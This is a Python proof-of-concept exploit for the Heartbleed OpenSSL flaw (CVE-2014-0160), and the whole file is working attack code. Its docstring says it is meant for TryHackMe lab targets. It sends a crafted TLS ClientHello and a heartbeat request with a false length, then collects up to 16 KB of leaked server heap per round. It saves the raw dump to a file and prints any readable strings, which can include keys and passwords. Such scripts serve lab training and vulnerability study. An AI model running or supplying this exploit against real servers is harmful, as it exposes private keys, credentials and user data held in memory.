#!/usr/bin/env python3
"""Minimal Heartbleed (CVE-2014-0160) memory-leak PoC for THM lab targets.

Usage: heartbleed.py <host> [port] [rounds]
Sends a TLS 1.1 ClientHello, then a heartbeat request claiming a 0x4000-byte
payload with none attached; a vulnerable OpenSSL echoes back up to 16 KB of
process heap. Printable leaked bytes are written to stdout, raw dump to leak.bin.
"""
import socket, struct, sys, time

HOST = sys.argv[1]
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 443
ROUNDS = int(sys.argv[3]) if len(sys.argv) > 3 else 1

def hello():
    ciphers = bytes.fromhex(
        "c014c00ac022c021003900380088008700" "87c00fc005003500840045004400"
        "c012c008c01cc01b00160013c00dc003000a" "c013c009c01fc01e00330032009a0099"
        "00450044c00ec004002f00960041c011c007c00cc002000500040015001200090014"
        "00110008000600030000ff".replace(" ", ""))
    # keep an even length list of 2-byte suites
    ciphers = ciphers[: len(ciphers) // 2 * 2]
    exts = bytes.fromhex("000f000101")  # heartbeat extension, peer_allowed_to_send
    body = (b"\x03\x02" + b"\x00" * 32 + b"\x00" +
            struct.pack(">H", len(ciphers)) + ciphers + b"\x01\x00" +
            struct.pack(">H", len(exts)) + exts)
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x02" + struct.pack(">H", len(hs)) + hs

HEARTBEAT = bytes.fromhex("1803020003014000")  # type 1 (request), claimed len 0x4000

def recvall(s, n, timeout=5):
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while len(buf) < n and time.time() < end:
        try:
            chunk = s.recv(n - len(buf))
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf

def recvrec(s):
    hdr = recvall(s, 5)
    if len(hdr) < 5:
        return None, None
    typ, _ver, ln = struct.unpack(">BHH", hdr)
    return typ, recvall(s, ln, 10)

def bleed():
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.send(hello())
    while True:  # wait for ServerHelloDone
        typ, pay = recvrec(s)
        if typ is None:
            return b""
        if typ == 22 and pay and pay[-4] == 0x0E:
            break
    s.send(HEARTBEAT)
    data = b""
    while True:
        typ, pay = recvrec(s)
        if typ is None:
            break
        if typ == 24:
            data += pay
            if len(data) >= 0x4000:
                break
        if typ == 21:
            break
    s.close()
    return data

all_data = b""
for _ in range(ROUNDS):
    all_data += bleed()
open("leak.bin", "wb").write(all_data)
print(f"[+] leaked {len(all_data)} bytes", file=sys.stderr)
import re
seen = set()
for run in re.findall(rb"[ -~]{12,}", all_data):  # printable strings, like strings(1)
    if run not in seen:
        seen.add(run)
        print(run.decode())
